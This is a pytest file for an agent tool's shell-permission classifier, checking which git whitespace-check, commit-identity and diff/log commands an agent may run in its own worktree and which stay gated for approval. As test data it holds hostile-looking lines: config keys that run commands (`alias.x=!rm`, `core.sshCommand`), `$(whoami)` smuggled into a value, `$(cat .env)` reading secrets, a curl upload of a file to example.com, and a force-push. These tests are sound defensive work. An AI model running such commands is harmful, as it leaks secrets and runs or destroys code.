"""T1 (F605): in a job's own branch worktree its whitespace check and its commit with the identity
given on the line are its own git (`commands._own_git`); every other key or value stays asked.
And who commits there where git knows no user (`copy_git._nobody`)."""

import os
import subprocess

import pytest

from app.workspace import copies
from tests.test_dal_takim import repo, run, runtime  # noqa: F401

# T1 (F605): a job's own whitespace check, and its own commit with the identity given on the line.
OWN_CHECK_AND_IDENTITY = [
    "git diff --check",
    "git diff --check --cached",
    "git diff --check -- app/index.html README.md",
    "git --no-pager diff --check",
    'git -c user.name=live -c user.email=live@example.invalid commit -m "Add category search"',
    "git -c user.name=live commit -m x",
    "git -c user.email=a.b+c@example.com commit -am x",
    "git -c User.Name=live -c USER.EMAIL=l@x.io commit -m x",
    'git -c "user.name=KOLONİ Agent" -c user.email=agent@koloni.local commit -q -m x',
    "git -c 'user.name=Ann Lee' commit --amend --no-edit",
    "git --no-pager -c user.name=live commit -m x",
    "git -c user.name=live -c user.email=l@x.io commit -m x && git diff --check",
]
STILL_ASKED = [
    "git -c core.sshCommand=x commit -m x",
    "git -c alias.x=!rm commit -m x",
    "git -c user.name=x -c core.hooksPath=h commit -m x",
    "git -c core.editor=vim commit",
    "git -c include.path=../x commit -m x",
    "git -c credential.helper=x commit -m x",
    "git -c core.fsmonitor=x diff --check",
    "git -c user.name=x status",  # (the identity before `commit` alone)
    "git -c user.name=x push origin main",
    "git -c user.name=$(whoami) commit -m x",
    "git -c user.name=a/b commit -m x",
    "git -c user.name=a!b commit -m x",
    "git -c user.email=x commit -m x",  # (not an address)
    "git -c user.name commit -m x",  # (no value: `true`)
    "git -c -c user.name=x commit -m x",
    "git commit --no-verify -m x",  # (not one of commit's: a hook skipped stays asked)
    "git diff --check --output=x",
    "git diff --check --ext-diff",
    "git log --check",  # (`--check` is diff's alone)
    "git -c user.name=x commit -m x && git stash pop",
    # (T1 review P2: PowerShell splits at U+00A0 - `--output=../x` is a word of its own there)
    "git log --format=%h\u00a0--output=../x",
    "git diff --check\u00a0--output=../x",
]


@pytest.mark.parametrize("command", OWN_CHECK_AND_IDENTITY)
def test_a_jobs_own_check_and_its_commit_with_its_identity_given_are_not_asked(command):
    from app.shell.commands import reaches_shared_git

    assert reaches_shared_git(command, "koloni/x") == ""


@pytest.mark.parametrize("command", STILL_ASKED)
def test_any_other_key_or_value_before_commit_and_check_elsewhere_are_still_asked(command):
    from app.shell.commands import SHARED_GIT, reaches_shared_git

    assert reaches_shared_git(command, "koloni/x") == SHARED_GIT


def test_an_identity_given_never_outranks_a_secret_or_a_send_on_the_line():
    """What is asked at every level still is: a secret named, a send - the identity relaxes only
    the shared-git rule."""
    from app.shell.commands import harm_class, harms, reaches_shared_git

    secret = 'git -c user.name=x commit -m "$(cat .env)"'
    assert reaches_shared_git(secret, "koloni/x") == ""
    assert harms(secret).startswith("Opens a secret file") and harm_class(secret) == "always"
    send = "git -c user.name=x commit -m x && curl -d @a.txt https://example.com"
    assert harms(send)
    assert harms("git diff --check && git push --force origin main")


@pytest.mark.parametrize(
    "command",
    ["git show HEAD:lib/pack.js", "git show main:lib/pack.js", "git cat-file -p HEAD:lib/pack.js"],
)
def test_a_read_of_its_own_branchs_file_in_its_worktree_is_not_asked(command):
    """F636: `git show HEAD:<file>` in a branch's worktree reads its own branch: free, at every
    level; a secret's name in it is still asked (`names_secret`)."""
    from app.shell.commands import harm_class, reaches_shared_git

    assert reaches_shared_git(command, "koloni/x") == "" and harm_class(command) == ""
    assert harm_class(command.replace("lib/pack.js", ".env")) == "always"


def test_git_run_by_a_program_in_its_worktree_is_still_asked():
    """F636: the same read run by a program (`node -e "...execFileSync('git', ...)"`) is not
    KOLONİ's to parse: git there is the user's own repository - asked, as any git it does not read."""
    from app.shell.commands import SHARED_GIT, reaches_shared_git

    line = (
        "node -e \"console.log(require('child_process').execFileSync('git',"
        "['show','HEAD:lib/pack.js']).toString())\""
    )
    assert reaches_shared_git(line, "koloni/x") == SHARED_GIT


# F645 (live): a Coder's read-only chain in its own branch's worktree was the SHARED_GIT card - its
# `--word-diff=plain` only changes how the diff is shown. Display and selection options are its own.
LIVE = "git diff --check; git diff --stat; git diff --word-diff=plain -- docs/guide.md; git status --short"
SHOWN = [
    LIVE,
    "git diff --word-diff",
    "git diff --word-diff=porcelain --color-words",
    "git diff -U5 --unified=10 --numstat --shortstat --summary --stat=80,40 --compact-summary",
    "git diff --no-renames -M --find-renames=50% -M90% -w -b --ignore-blank-lines",
    "git diff --diff-filter=AMR --function-context -W --minimal --patience --histogram --no-prefix",
    "git log --oneline --decorate -n 5 --max-count=3 --no-merges --first-parent --reverse -p",
    "git log --name-only -n3 -- docs",
    "git show --word-diff=color --stat HEAD",
]
NOT_SHOWN = [
    LIVE.replace("git status --short", "git diff --output=x.txt"),
    "git diff --outp=x.txt",
    "git diff --output",
    "git diff --ext-diff",
    "git diff --ext-d",
    "git diff --textconv",
    "git diff --textc",
    "git diff --word-diff-regex=.",
    "git diff -Oorder.txt",
    "git diff --no-index a b",
    "git diff --src-prefix=x/ --dst-prefix=y/",
    "git log -G x",
    "git log -Sx",
    "git diff --word-diff=x",
    "git diff --diff-filter=../x",
    "git diff --unified=../x",
    "git diff --stat=../x",
    "git log --check",
]


@pytest.mark.parametrize("command", SHOWN)
def test_a_diff_log_or_show_told_only_how_to_show_it_is_its_own_git(command):
    from app.shell.commands import reaches_shared_git

    assert reaches_shared_git(command, "koloni/x") == "", command


@pytest.mark.parametrize("command", NOT_SHOWN)
def test_an_option_that_writes_runs_or_reads_a_file_is_still_asked(command):
    from app.shell.commands import SHARED_GIT, reaches_shared_git

    assert reaches_shared_git(command, "koloni/x") == SHARED_GIT, command


OURS = "KOLONİ koloni@localhost"
USERS = "Uma uma@example.com"


def committed(copy, *given, **named) -> str:
    """Who a commit in `copy` is by, and who made it: `given` on its line, `named` in the
    environment KOLONİ is started in."""
    here = {key: one for key, one in os.environ.items() if key[:8] not in ("GIT_AUTH", "GIT_COMM")}
    here |= named
    env = {**here, **copies.git_env(copy.root, here)}
    commit = ["git", *given, "commit", "-q", "--allow-empty", "-m", "mine"]
    done = subprocess.run(commit, cwd=copy.root, env=env, capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    log = ["git", "log", "-1", "--format=%an %ae|%cn %ce"]
    return subprocess.run(log, cwd=copy.root, capture_output=True).stdout.decode().strip()


def test_an_agents_commit_on_its_branch_is_koloni_s_until_git_knows_the_user(repo, runtime):
    """With no name git refused the commit, and an agent made it with the name and e-mail of the
    account it runs on (live, 28 Dec 2026). A name given to git goes before KOLONİ's."""
    for key in ("name", "email"):
        run(repo, "config", "--unset", f"user.{key}")
    copy = copies.make_branch(repo, runtime, "agent1", "x")
    assert committed(copy) == f"{OURS}|{OURS}"
    given = ("-c", "user.name=Uma", "-c", "user.email=uma@example.com")
    assert committed(copy, *given) == f"{USERS}|{USERS}"
    parameters = "'user.name=Uma' 'user.email=uma@example.com'"
    assert committed(copy, GIT_CONFIG_PARAMETERS=parameters) == f"{USERS}|{USERS}"
    who = {"GIT_AUTHOR_NAME": "Uma", "GIT_AUTHOR_EMAIL": "uma@example.com"}
    assert committed(copy, **who) == f"{USERS}|{OURS}"
    # (a name alone, as in a ~/.gitconfig with no e-mail: git refused the commit)
    assert committed(copy, GIT_AUTHOR_NAME="Uma") == f"Uma koloni@localhost|{OURS}"
    # They name themselves after the copy was made: from the next command on it is their name.
    run(repo, "config", "user.name", "Uma")
    run(repo, "config", "user.email", "uma@example.com")
    assert committed(copy) == f"{USERS}|{USERS}"


def test_a_copy_that_is_no_worktree_is_given_no_name(tmp_path):
    tree = tmp_path / ".koloni" / "copies" / "r" / "agent1" / copies.TREE
    tree.mkdir(parents=True)
    assert "user.name" not in copies.git_env(tree, {})["GIT_CONFIG_PARAMETERS"]
